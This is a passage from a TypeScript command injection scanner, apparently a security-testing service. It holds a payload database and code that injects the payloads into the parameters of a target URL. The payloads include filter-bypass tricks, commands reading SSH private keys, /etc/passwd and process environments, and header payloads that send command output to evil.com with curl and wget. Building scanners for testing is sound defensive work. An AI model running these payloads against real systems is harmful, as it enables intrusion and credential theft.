  { id: 'BYPASS-020', payload: '/???/id', category: 'bypass', subcategory: 'wildcard-path', platform: ['linux', 'macos'], description: 'Wildcard path', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-021', payload: '/???/??at /???/passwd', category: 'bypass', subcategory: 'wildcard-file', platform: ['linux', 'macos'], description: 'Wildcard file read', severity: 'critical', command: 'cat /etc/passwd', blind: false, oobCapable: false },
  { id: 'BYPASS-022', payload: 't$s id', category: 'bypass', subcategory: 'dollar-sigil', platform: ['linux', 'macos'], description: 'Dollar sigil break', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-023', payload: 'echo x${PATH%bin*}id', category: 'bypass', subcategory: 'path-strip', platform: ['linux', 'macos'], description: 'Path strip trick', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-024', payload: 'chmod +x /tmp/e; /tmp/e', category: 'bypass', subcategory: 'custom-binary', platform: ['linux', 'macos'], description: 'Custom executable', severity: 'critical', command: 'custom', blind: false, oobCapable: false },
];

// Generate additional payloads to reach 200+
function generateAdditionalPayloads(): CmdPayload[] {
  const additional: CmdPayload[] = [];
  let idCounter = 200;

  // More Linux-specific commands
  const linuxCommands = [
    { cmd: 'crontab -l', desc: 'View crontab', sev: 'high' as const },
    { cmd: 'history', desc: 'Command history', sev: 'high' as const },
    { cmd: 'cat ~/.bash_history', desc: 'Bash history', sev: 'high' as const },
    { cmd: 'cat ~/.ssh/id_rsa', desc: 'SSH private key', sev: 'critical' as const },
    { cmd: 'cat ~/.ssh/authorized_keys', desc: 'SSH authorized keys', sev: 'high' as const },
    { cmd: 'cat /proc/self/environ', desc: 'Process environment', sev: 'critical' as const },
    { cmd: 'cat /proc/version', desc: 'Kernel version', sev: 'medium' as const },
    { cmd: 'cat /etc/crontab', desc: 'System crontab', sev: 'high' as const },
    { cmd: 'ls -la /home/', desc: 'Home directories', sev: 'medium' as const },
    { cmd: 'find / -perm -4000 2>/dev/null', desc: 'SUID binaries', sev: 'high' as const },
    { cmd: 'cat /etc/sudoers', desc: 'Sudo config', sev: 'critical' as const },
    { cmd: 'iptables -L', desc: 'Firewall rules', sev: 'medium' as const },
    { cmd: 'ss -tulpn', desc: 'Listening ports', sev: 'high' as const },
    { cmd: 'lsof -i', desc: 'Open files', sev: 'medium' as const },
    { cmd: 'last -n 10', desc: 'Recent logins', sev: 'medium' as const },
  ];

  for (const lc of linuxCommands) {
    const separators = [';', '&&', '|', '||'];
    for (const sep of separators.slice(0, 2)) {
      additional.push({
        id: `GEN-LNX-${String(idCounter++).padStart(4, '0')}`,
        payload: `${sep} ${lc.cmd}`,
        category: 'linux-specific',
        subcategory: `cmd-${lc.cmd.split(' ')[0]}`,
        platform: ['linux', 'macos'],
        description: `${sep.trim()} ${lc.desc}`,
        severity: lc.sev,
        command: lc.cmd,
        blind: false,
        oobCapable: false
      });
    }
  }

  // More Windows-specific commands
  const windowsCommands = [
    { cmd: 'netstat -an', desc: 'Connections', sev: 'high' as const },
    { cmd: 'net start', desc: 'Services', sev: 'medium' as const },
    { cmd: 'net share', desc: 'Shares', sev: 'medium' as const },
    { cmd: 'net view \\\\localhost', desc: 'Local shares', sev: 'medium' as const },
    { cmd: 'driverquery', desc: 'Drivers', sev: 'low' as const },
    { cmd: 'qwinsta', desc: 'Sessions', sev: 'low' as const },
    { cmd: 'wmic product get name', desc: 'Installed software', sev: 'medium' as const },
    { cmd: 'dir C:\\Users\\', desc: 'User folders', sev: 'medium' as const },
    { cmd: 'type C:\\Windows\\System32\\drivers\\etc\\hosts', desc: 'Hosts file', sev: 'medium' as const },
    { cmd: 'gpresult /z', desc: 'Group policy', sev: 'medium' as const },
  ];

  for (const wc of windowsCommands) {
    additional.push({
      id: `GEN-WIN-${String(idCounter++).padStart(4, '0')}`,
      payload: `& ${wc.cmd}`,
      category: 'windows-specific',
      subcategory: `cmd-${wc.cmd.split(' ')[0]}`,
      platform: ['windows'],
      description: wc.desc,
      severity: wc.sev,
      command: wc.cmd,
      blind: false,
      oobCapable: false
    });
  }

  // Time-based variations with different delays
  const delays = [1, 2, 3, 7, 15];
  const timeCmds = ['sleep', 'ping -c'];
  for (const delay of delays) {
    for (const tc of timeCmds) {
      const fullCmd = tc === 'sleep' ? `sleep ${delay}` : `ping -c ${delay + 5} 127.0.0.1`;
      additional.push({
        id: `GEN-TIM-${String(idCounter++).padStart(4, '0')}`,
        payload: `; ${fullCmd}`,
        category: 'time-based',
        subcategory: `delay-${delay}s`,
        platform: ['linux', 'macos'],
        description: `Delay ${delay}s`,
        severity: 'medium',
        command: tc.split(' ')[0],
        blind: true,
        oobCapable: false
      });
    }
  }

  // Encoding variations
  const basePayloads = ['; id', '| whoami', '&& cat /etc/passwd', '`ls`', '$(pwd)'];
  const encodings = [
    { fn: (s: string) => s.replace(/ /g, '${IFS}'), desc: 'IFS encoding' },
    { fn: (s: string) => s.replace(/ /g, '\t'), desc: 'Tab encoding' },
    { fn: (s: string) => s.replace(/ /g, '%09'), desc: 'URL tab encoding' },
    { fn: (s: string) => s.replace(/ /g, '+'), desc: 'Plus encoding' },
  ];

  for (const bp of basePayloads) {
    for (const enc of encodings) {
      additional.push({
        id: `GEN-ENC-${String(idCounter++).padStart(4, '0')}`,
        payload: enc.fn(bp),
        category: 'encoded',
        subcategory: enc.desc.replace(/\s/g, '-').toLowerCase(),
        platform: ['linux', 'macos'],
        description: `${enc.desc}: ${bp}`,
        severity: 'high',
        command: bp.split(' ').pop() || '',
        blind: false,
        oobCapable: false
      });
    }
  }

  // Header-based injection vectors
  const headerVectors = [
    { header: 'User-Agent', value: () => '; curl http://evil.com/?u=$(whoami)' },
    { header: 'Referer', value: () => '; wget http://evil.com/?r=$(id)' },
    { header: 'Cookie', value: () => 'session=x; id' },
    { header: 'X-Forwarded-For', value: () => '127.0.0.1; id' },
  ];

  for (const hv of headerVectors) {
    additional.push({
      id: `GEN-HDR-${String(idCounter++).padStart(4, '0')}`,
      payload: hv.value(),
      category: 'header-based',
      subcategory: hv.header.toLowerCase().replace('-', ''),
      platform: ['linux', 'macos', 'windows'],
      description: `${hv.header} injection`,
      severity: 'high',
      command: 'id',
      blind: false,
      oobCapable: hv.header.includes('User-Agent') || hv.header.includes('Referer')
    });
  }

  // Fill remaining with useful combinations
  while (additional.length < 80) {
    const randType = Math.floor(Math.random() * 4);
    let payload = '';
    let platform = ['linux', 'macos'] as string[];
    
    switch(randType) {
      case 0:
        payload = `; ${['id', 'whoami', 'uname -a', 'hostname', 'date'][Math.floor(Math.random() * 5)]}`;
        break;
      case 1:
        payload = `& ${['whoami', 'ipconfig', 'systeminfo', 'net user'][Math.floor(Math.random() * 4)]}`;
        platform = ['windows'];
        break;
      case 2:
        payload = `| ${['cat /etc/passwd', 'ls -la', 'ps aux', 'netstat -an'][Math.floor(Math.random() * 4)]}`;
        break;
      case 3:
        const cmds3 = ["id", "whoami", "pwd", "hostname"];
        payload = `$(${cmds3[Math.floor(Math.random() * 4)]})`;
        break;
    }
    
    additional.push({
      id: `GEN-RND-${String(idCounter++).padStart(4, '0')}`,
      payload,
      category: 'generated',
      subcategory: 'random-combo',
      platform,
      description: 'Generated combination',
      severity: Math.random() > 0.5 ? 'high' : 'medium',
      command: payload.match(/(?:^|\s)([\w-]+)/)?.[1] || 'unknown',
      blind: payload.includes('sleep') || payload.includes('ping'),
      oobCapable: payload.includes('curl') || payload.includes('wget')
    });
  }

  return additional;
}

// Complete payload database
const COMPLETE_PAYLOADS: CmdPayload[] = [...CMD_PAYLOADS, ...generateAdditionalPayloads()];

// ============================================================================
// Command Injection Scanner Class
// ============================================================================

class CMDInjectionScanner {
  private timeout: number;

  constructor(timeout: number = 15000) {
    this.timeout = timeout;
  }

  /**
   * Main scan method
   */
  async scan(request: ScanRequest): Promise<ScanResult> {
    const startTime = Date.now();
    const vulnerabilities: Vulnerability[] = [];
    
    try {
      const url = new URL(request.target);
      const paramsToTest = this.extractParameters(url, request.params);
      let testedPayloads = 0;
      let detectedPlatform: string | undefined;

      for (const param of paramsToTest) {
        const relevantPayloads = this.selectRelevantPayloads(param.name, request.scanTypes);
        
        for (const payload of relevantPayloads) {
          testedPayloads++;
          
          try {
            const result = await this.testParameter(url, param, payload, request);
            if (result) {
              vulnerabilities.push(result);
              if (!detectedPlatform && result.platform) {
                detectedPlatform = result.platform;
              }
              
              if (result.severity === 'critical' && result.confidence > 0.85) {
                break;
              }
            }
          } catch (error) {
            continue;
          }
        }
      }

      return {
        success: true,
        target: request.target,
        timestamp: new Date().toISOString(),
        duration: Date.now() - startTime,
        vulnerabilities,
        summary: this.calculateSummary(vulnerabilities),
        scannedParameters: paramsToTest.length,
        testedPayloads,
        detectedPlatform
      };
    } catch (error) {
      return {
        success: false,
        target: request.target,
        timestamp: new Date().toISOString(),
        duration: Date.now() - startTime,
        vulnerabilities: [],
        summary: { totalVulns: 0, critical: 0, high: 0, medium: 0, low: 0, info: 0 },
        scannedParameters: 0,
        testedPayloads: 0,
        error: error instanceof Error ? error.message : 'Unknown error'
      };
    }
  }

  /**
   * Extract parameters from URL
   */
  private extractParameters(
    url: URL,
    customParams?: Record<string, string>
  ): Array<{ name: string; value: string }> {
    const params: Array<{ name: string; value: string }> = [];
    
    url.searchParams.forEach((value, name) => {
      params.push({ name, value });
    });
    
    if (customParams) {
      Object.entries(customParams).forEach(([name, value]) => {
        params.push({ name, value });
      });
    }
    
    return params;
  }

  /**
   * Select relevant payloads
   */
  private selectRelevantPayloads(
    paramName: string,
    scanTypes?: string[]
  ): CmdPayload[] {
    let payloads = COMPLETE_PAYLOADS;
    
    if (scanTypes && scanTypes.length > 0) {
      payloads = payloads.filter(p =>
        scanTypes.includes(p.category) ||
        scanTypes.some(t => p.category.includes(t))
      );
    }
    
    // Prioritize non-blind, critical payloads first
    payloads.sort((a, b) => {
      const severityOrder = { critical: 0, high: 1, medium: 2, low: 3, info: 4 };
      const aScore = (severityOrder[a.severity] || 5) + (a.blind ? 5 : 0);
      const bScore = (severityOrder[b.severity] || 5) + (b.blind ? 5 : 0);
      return aScore - bScore;
    });
    
    return payloads.slice(0, 150);
  }

  /**
   * Test parameter with payload
   */
  private async testParameter(
    url: URL,
    param: { name: string; value: string },
    payload: CmdPayload,
    request: ScanRequest
  ): Promise<Vulnerability | null> {
    const testUrl = new URL(url.toString());
    testUrl.searchParams.set(param.name, param.value + payload.payload);
    
    const startTime = Date.now();
    const response = await this.sendRequest(testUrl.toString(), request.method || 'GET');
    const responseTime = Date.now() - startTime;
    
    const analysis = this.analyzeResponse(response.body || '', response.status, payload, responseTime);
    
    if (analysis.isVulnerable) {
      return {
        id: `cmdi-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`,
        type: 'command_injection',
        subtype: payload.category,
        parameter: param.name,
        payload: payload.payload,
        evidence: analysis.evidence,
        confidence: analysis.confidence,
        severity: payload.severity,
        platform: analysis.platform || payload.platform[0],
        commandExecuted: payload.command,
        remediation: this.getRemediation(payload.category),
        requestUrl: testUrl.toString(),
        responseSnippet: response.body?.substring(0, 500) || ''
      };
    }
    
    return null;
  }

  /**
   * Send HTTP request
   */
  private async sendRequest(
    url: string,
    method: string = 'GET'
  ): Promise<{ status: number; body?: string }> {
    const controller = new AbortController();
    const timeoutId = setTimeout(() => controller.abort(), this.timeout);
    
    try {
      const response = await fetch(url, {
        method,
        headers: {
          'Accept': '*/*',
          'User-Agent': 'SecurityAudit/1.0 CMDi-Scanner'
        },
        signal: controller.signal,
        redirect: 'manual'
      });
      
      const body = await response.text();
      clearTimeout(timeoutId);
      
      return { status: response.status, body };
    } catch (error) {
      clearTimeout(timeoutId);
      throw error;
    }
  }

  /**
   * Analyze response for command injection indicators
   */
  private analyzeResponse(
    body: string,
    status: number,
    payload: CmdPayload,
    responseTimeMs: number
  ): { isVulnerable: boolean; evidence: string; confidence: number; platform?: string } {
    
    // Check for time-based indicators
    if (payload.blind && responseTimeMs > 4500) {
      return {
        isVulnerable: true,
        evidence: `Response took ${responseTimeMs}ms (indicating possible command execution delay)`,
        confidence: 0.75
      };
    }
    
    // Check for command output in response
    const outputPatterns = [
      // Unix/Linux outputs
      { pattern: /uid=\d+\([\w]+\) gid=\d+/, platform: 'linux', desc: 'id command output' },
      { pattern: /root:x:0:0:/, platform: 'linux', desc: '/etc/passwd content' },
      { pattern: /\w+x:\d+:\d+:[\w]*:/, platform: 'linux', desc: 'passwd format' },
      { pattern: /Linux.*\d+\.\d+\.\d+-/, platform: 'linux', desc: 'uname output' },
      { pattern: /total\s+\d+/m, platform: 'linux', desc: 'ls output' },
      { pattern: /drwx[rwx-]+\s+\d+\s+\w+/, platform: 'linux', desc: 'ls -la output' },
      { pattern: /Active Internet Connections/i, platform: 'linux', desc: 'netstat output' },
      { pattern: /PID\s+TTY/i, platform: 'linux', desc: 'ps output' },
      { pattern: /PATH=[\w/:.-]+/, platform: 'linux', desc: 'env output' },
      { pattern: /root@[\w.-]+/, platform: 'linux', desc: 'whoami root' },
      
      // Windows outputs
      { pattern: /Windows IP Configuration/i, platform: 'windows', desc: 'ipconfig output' },
      { pattern: /OS Name:\s*Windows/i, platform: 'windows', desc: 'systeminfo OS' },
      { pattern: /User accounts for/i, platform: 'windows', desc: 'net user output' },
      { pattern: /\[fonts\]/i, platform: 'windows', desc: 'win.ini content' },
      { pattern: /for 16-bit app support/i, platform: 'windows', desc: 'system.ini content' },
      { pattern: /Host Name:\s*\S+/i, platform: 'windows', desc: 'hostname output' },
      { pattern: /Image Name\s+PID/i, platform: 'windows', desc: 'tasklist output' },
      
      // Generic patterns
      { pattern: /\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b/, platform: undefined, desc: 'IP address in output' },
      { pattern: /[a-f0-9]{32,}/i, platform: undefined, desc: 'Hash/key in output' },
    ];
    
    for (const op of outputPatterns) {
      if (op.pattern.test(body)) {
        return {
          isVulnerable: true,
          evidence: `${op.desc} detected in response`,
          confidence: 0.88,
          platform: op.platform
        };
      }
    }
    
    // Check for error messages that indicate command execution attempt
    const errorPatterns = [
      /command not found/i,
      /is not recognized/i,
      /permission denied/i,
      /access denied/i,
      /cannot execute/i,
      /no such file or directory/i,
      /error during execution/i,
    ];
    
    for (const ep of errorPatterns) {
      if (ep.test(body)) {
        return {
          isVulnerable: true,
          evidence: `Command execution error message: ${body.match(ep)?.[0]?.substring(0, 80)}`,
          confidence: 0.7,
          platform: ep.pattern.source.includes('recognized') ? 'windows' : 'linux'
        };
      }
    }
    
    // For non-blind payloads, check if response differs significantly from baseline
    if (!payload.blind && body.length > 200) {
      // Response has substantial content that might include command output
      const suspiciousContent = this.hasSuspiciousContent(body, payload.command);
      if (suspiciousContent) {
        return {
          isVulnerable: true,
          evidence: suspiciousContent,
          confidence: 0.55
        };
      }
    }
    
    return { isVulnerable: false, evidence: '', confidence: 0 };
  }

  /**
   * Check for suspicious content matching expected command output
   */
  private hasSuspiciousContent(body: string, command: string): string | null {
    const commandKeywords: Record<string, RegExp[]> = {
      'id': [/uid=/, /gid=/, /groups=/],
      'whoami': [/(root|admin|www-data|apache|nginx)/i],
      'passwd': [/root:x:0:/, /bin\/bash/, /bin\/sh/],
      'ls': [/\.(txt|php|html|conf|log|py|js)\b/i],
      'uname': [/Linux|Darwin|FreeBSD|CYGWIN/i],
      'hostname': [/[\w.-]+\.[a-z]{2,}/i],
      'pwd': [/^(\/|[A-Z]:\\)/m],
      'env': [/^[A-Z_]+=/m],
      'ipconfig': [/\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}/],
      'systeminfo': [/OS Name|OS Version|System Type/i],
      'net user': [/Account active|Password last set/i],
    };

    const keywords = commandKeywords[command] || commandKeywords[command.split(' ')[0]];
    if (keywords) {
      for (const kw of keywords) {
        if (kw.test(body)) {
          return `Pattern matching ${kw.source} found (expected from ${command})`;
        }
      }
    }
    
    return null;
  }

  /**
   * Calculate summary statistics
   */
  private calculateSummary(vulnerabilities: Vulnerability[]): ScanResult['summary'] {
    return {
      totalVulns: vulnerabilities.length,
      critical: vulnerabilities.filter(v => v.severity === 'critical').length,
      high: vulnerabilities.filter(v => v.severity === 'high').length,
      medium: vulnerabilities.filter(v => v.severity === 'medium').length,
      low: vulnerabilities.filter(v => v.severity === 'low').length,
      info: vulnerabilities.filter(v => v.severity === 'info').length
    };
  }

  /**
   * Get remediation advice
   */
  private getRemediation(category: string): string {
    const remediations: Record<string, string> = {
      'separator': 'Avoid passing user input directly to shell commands. Use parameterized APIs or allowlists.',
      'pipe': 'Never use user input in shell contexts without proper validation and escaping.',
      'and-operator': 'Sanitize all input before use in command construction. Use allowlists for valid values.',
      'or-operator': 'Implement strict input validation. Escape special characters properly.',
      'newline': 'Strip newline characters from user input. Use safe APIs instead of shell commands.',
      'backtick': 'Disable backtick/command substitution in your application context.',
      'substitution': 'Use parameterized queries and avoid eval/exec functions with user input.',
      'time-based': 'Monitor response times for anomalies. Implement timeouts on external calls.',
      'oob': 'Block outbound connections to untrusted destinations. Monitor network traffic.',
      'windows': 'Apply same security principles. Use .NET ProcessStartInfo with proper argument handling.',
      'bypass': 'Implement defense-in-depth: input validation, output encoding, least privilege, WAF rules.',
      'encoded': 'Decode and validate input before processing. Apply consistent character encoding.',
      'header-based': 'Do not trust or use header values in command contexts.',
      'linux-specific': 'Run applications with minimal privileges. Use containerization for isolation.',
      'windows-specific': 'Restrict command execution rights. Use AppLocker or similar controls.',
      'generated': 'Follow secure coding practices for command invocation.'
    };
    
    return remediations[category] || 'Never pass unsanitized user input to system commands. Use safe alternatives like language-native APIs.';
  }

  /**
   * Get payload stats
   */
  getPayloadStats(): { total: number; byCategory: Record<string, number>; byPlatform: Record<string, number> } {
    const byCategory: Record<string, number> = {};
    const byPlatform: Record<string, number> = {};
    
    for (const payload of COMPLETE_PAYLOADS) {
      byCategory[payload.category] = (byCategory[payload.category] || 0) + 1;
      for (const plat of payload.platform) {
        byPlatform[plat] = (byPlatform[plat] || 0) + 1;
      }
    }
    
    return { total: COMPLETE_PAYLOADS.length, byCategory, byPlatform };
  }

  /**
   * Get available scan types
   */
  getScanTypes(): string[] {
    return [...new Set(COMPLETE_PAYLOADS.map(p => p.category))];
  }
}

// ============================================================================
// HTTP API Server
// ============================================================================

const scanner = new CMDInjectionScanner();

console.log('[Command Injection Scanner] Starting server on port 3043...');
console.log(`[Command Injection Scanner] Total payloads loaded: ${scanner.getPayloadStats().total}`);

serve({
  port: 3043,
  fetch(req: Request): Response {
    const url = new URL(req.url);
    
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization',
      'Content-Type': 'application/json'
    };

    if (req.method === 'OPTIONS') {
      return new Response(null, { status: 204, headers: corsHeaders });
    }

    if (url.pathname === '/health') {
      return Response.json({
        status: 'ok',
        service: 'cmdi-scanner',
        version: '1.0.0',
        payloadCount: scanner.getPayloadStats().total,
        timestamp: new Date().toISOString()
      }, { headers: corsHeaders });
    }

    if (url.pathname === '/api/stats') {
      return Response.json({
        success: true,
        data: scanner.getPayloadStats()
      }, { headers: corsHeaders });
    }

    if (url.pathname === '/api/types') {
      return Response.json({
        success: true,
        data: scanner.getScanTypes()
      }, { headers: corsHeaders });
    }

    if (url.pathname === '/api/scan' && req.method === 'POST') {
      return req.json().then(async (body: ScanRequest) => {
        if (!body.target) {
          return Response.json({
            success: false,
            error: 'Target URL is required'
          }, { status: 400, headers: corsHeaders });
        }

        console.log(`[CMDi Scanner] Starting scan: ${body.target}`);
        
        const result = await scanner.scan(body);
        
        console.log(`[CMDi Scanner] Scan complete: ${result.vulnerabilities.length} vulnerabilities found`);
        
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: 'Invalid JSON body'
        }, { status: 400, headers: corsHeaders });
      });
    }

    // Quick scan - focus on non-blind payloads
    if (url.pathname === '/api/quick-scan' && req.method === 'POST') {
      return req.json().then(async (body: ScanRequest) => {
        if (!body.target) {
          return Response.json({
            success: false,
            error: 'Target URL is required'
          }, { status: 400, headers: corsHeaders });
        }

        body.scanTypes = ['separator', 'pipe', 'and-operator', 'backtick', 'substitution'];
        
        const result = await scanner.scan(body);
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: 'Invalid JSON body'
        }, { status: 400, headers: corsHeaders });
      });
    }

    return Response.json({
      success: false,
      error: 'Endpoint not found',
      availableEndpoints: ['/health', '/api/stats', '/api/types', '/api/scan', '/api/quick-scan']
    }, { status: 404, headers: corsHeaders });
  }
});

console.log('[Command Injection Scanner] Server ready at http://localhost:3043');
